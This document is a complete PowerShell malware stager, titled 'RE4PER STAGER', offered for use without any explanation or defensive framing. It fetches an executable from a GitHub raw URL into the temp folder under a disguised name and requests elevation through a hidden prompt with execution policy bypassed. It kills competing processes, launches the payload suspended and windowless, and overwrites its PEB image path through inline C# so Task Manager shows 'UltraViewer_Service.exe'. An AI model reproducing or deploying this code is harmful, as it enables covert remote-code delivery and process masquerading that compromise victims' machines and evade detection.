# ============================================================
# RE4PER STAGER — No .exe on disk, PEB Name Spoof for C++
# ============================================================

# ---- CONFIG ----
$PayloadUrl   = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/%7EWRL087ds.tmp"
$RealName     = "UltraViewer_Service.exe" # The name Task Manager will display
$TempDir      = $env:TEMP
$StagePath    = Join-Path $TempDir "~WRL087ds.tmp"

# ---- HELPERS ----
function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $p  = New-Object Security.Principal.WindowsPrincipal($id)
    return $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Get-Payload {
    param([string]$url, [string]$dest)
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
    try { $wc.DownloadFile($url, $dest); return $true } catch { return $false } finally { $wc.Dispose() }
}

function Test-PE {
    param([string]$path)
    if (-not (Test-Path $path)) { return $false }
    $fs = [System.IO.File]::OpenRead($path)
    try {
        $br = New-Object System.IO.BinaryReader($fs)
        if ($fs.Length -lt 64) { return $false }
        $fs.Position = 0
        if ($br.ReadUInt16() -ne 0x5A4D) { return $false }
        $fs.Position = 0x3C
        $peOff = $br.ReadUInt32()
        if ($peOff -ge $fs.Length - 4) { return $false }
        $fs.Position = $peOff
        return ($br.ReadUInt32() -eq 0x00004550)
    } catch { return $false } finally { $fs.Close() }
}

function Stop-Conflicts {
    param([string]$Name)
    if ([string]::IsNullOrWhiteSpace($Name)) { return }
    $base = $Name -replace '\.exe$', ''
    Get-Process -Name $base -ErrorAction SilentlyContinue | ForEach-Object {
        try { Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue } catch {}
    }
    Start-Sleep -Milliseconds 600
}

# ---- C# INTEROP (PEB IMAGE PATH SPOOF) ----
$code = @"
using System;
using System.Runtime.InteropServices;
using System.Text;

public class PebSpoofer {
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern bool CreateProcess(
        string lpApplicationName, string lpCommandLine,
        IntPtr lpProcessAttributes, IntPtr lpThreadAttributes,
        bool bInheritHandles, uint dwCreationFlags, IntPtr lpEnvironment,
        string lpCurrentDirectory, ref STARTUPINFO lpStartupInfo,
        out PROCESS_INFORMATION lpProcessInformation);

    [DllImport("ntdll.dll")]
    public static extern int NtQueryInformationProcess(IntPtr processHandle, int processInformationClass, ref PROCESS_BASIC_INFORMATION processInformation, int processInformationLength, out int returnLength);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int dwSize, out IntPtr lpNumberOfBytesRead);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, int nSize, out IntPtr lpNumberOfBytesWritten);

    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool ResumeThread(IntPtr hThread);
    
    [DllImport("kernel32.dll", SetLastError = true)]
    public static extern bool CloseHandle(IntPtr hObject);

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    public struct STARTUPINFO {
        public uint cb; public string lpReserved; public string lpDesktop; public string lpTitle;
        public uint dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
        public short wShowWindow, cbReserved2; public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION {
        public IntPtr hProcess, hThread; public uint dwProcessId, dwThreadId;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_BASIC_INFORMATION {
        public IntPtr Reserved1;
        public IntPtr PebBaseAddress;
        public IntPtr Reserved2_0;
        public IntPtr Reserved2_1;
        public IntPtr UniqueProcessId;
        public IntPtr Reserved3;
    }

    public static bool Run(string realPath, string spoofName) {
        STARTUPINFO si = new STARTUPINFO();
        si.cb = (uint)Marshal.SizeOf(si);
        si.dwFlags = 0x00000001; // STARTF_USESHOWWINDOW
        si.wShowWindow = 0;      // SW_HIDE
        PROCESS_INFORMATION pi = new PROCESS_INFORMATION();
        
        // CREATE_SUSPENDED (0x04) | CREATE_NO_WINDOW (0x08000000)
        uint flags = 0x00000004 | 0x08000000;

        // We launch the .tmp file directly. 
        if (!CreateProcess(realPath, "\"" + realPath + "\"", IntPtr.Zero, IntPtr.Zero, false, flags, IntPtr.Zero, System.IO.Path.GetDirectoryName(realPath), ref si, out pi)) {
            return false;
        }

        PROCESS_BASIC_INFORMATION pbi = new PROCESS_BASIC_INFORMATION();
        int retLen = 0;
        NtQueryInformationProcess(pi.hProcess, 0, ref pbi, Marshal.SizeOf(pbi), out retLen);

        bool is64 = Environment.Is64BitProcess; // If powershell is 64-bit
        
        byte[] pParamsPtrBytes = new byte[is64 ? 8 : 4];
        IntPtr bytesRead;
        
        // PEB->ProcessParameters
        ReadProcessMemory(pi.hProcess, (IntPtr)((long)pbi.PebBaseAddress + (is64 ? 0x20 : 0x10)), pParamsPtrBytes, pParamsPtrBytes.Length, out bytesRead);
        long pParams = is64 ? BitConverter.ToInt64(pParamsPtrBytes, 0) : BitConverter.ToInt32(pParamsPtrBytes, 0);

        // ProcessParameters->ImagePathName (UNICODE_STRING)
        byte[] usBytes = new byte[16];
        ReadProcessMemory(pi.hProcess, (IntPtr)(pParams + (is64 ? 0x60 : 0x38)), usBytes, 16, out bytesRead);
        
        IntPtr bufPtr = is64 ? (IntPtr)BitConverter.ToInt64(usBytes, 8) : (IntPtr)BitConverter.ToInt32(usBytes, 4);
        ushort maxLen = BitConverter.ToUInt16(usBytes, 2);

        // We write the fake name directly over the buffer
        byte[] newPathBytes = Encoding.Unicode.GetBytes(spoofName);
        if (newPathBytes.Length <= maxLen) {
            WriteProcessMemory(pi.hProcess, bufPtr, new byte[maxLen], maxLen, out bytesRead); // Clear old
            WriteProcessMemory(pi.hProcess, bufPtr, newPathBytes, newPathBytes.Length, out bytesRead); // Write new
            
            // Update UNICODE_STRING Length
            byte[] newLenBytes = BitConverter.GetBytes((ushort)newPathBytes.Length);
            WriteProcessMemory(pi.hProcess, (IntPtr)(pParams + (is64 ? 0x60 : 0x38)), newLenBytes, 2, out bytesRead);
        }

        ResumeThread(pi.hThread);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return true;
    }
}
"@

Add-Type -TypeDefinition $code -Language CSharp

# ---- MAIN ----
if (-not (Test-Admin)) {
    $self = $MyInvocation.MyCommand.Path
    if ($self) {
        Start-Process powershell.exe -ArgumentList "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$self`"" -Verb RunAs -WindowStyle Hidden
        [System.Environment]::Exit(0)
    }
}

# 1. Download .tmp
if (-not (Get-Payload -url $PayloadUrl -dest $StagePath)) { [System.Environment]::Exit(1) }
if (-not (Test-PE -path $StagePath)) { Remove-Item $StagePath -Force; [System.Environment]::Exit(1) }

# 2. Kill conflicts
Stop-Conflicts -Name $RealName

# 3. Execute .tmp directly, spoof PEB name
$null = [PebSpoofer]::Run($StagePath, $RealName)

# 4. Exit PowerShell (leave .tmp on disk for the running process)
[System.Environment]::Exit(0)
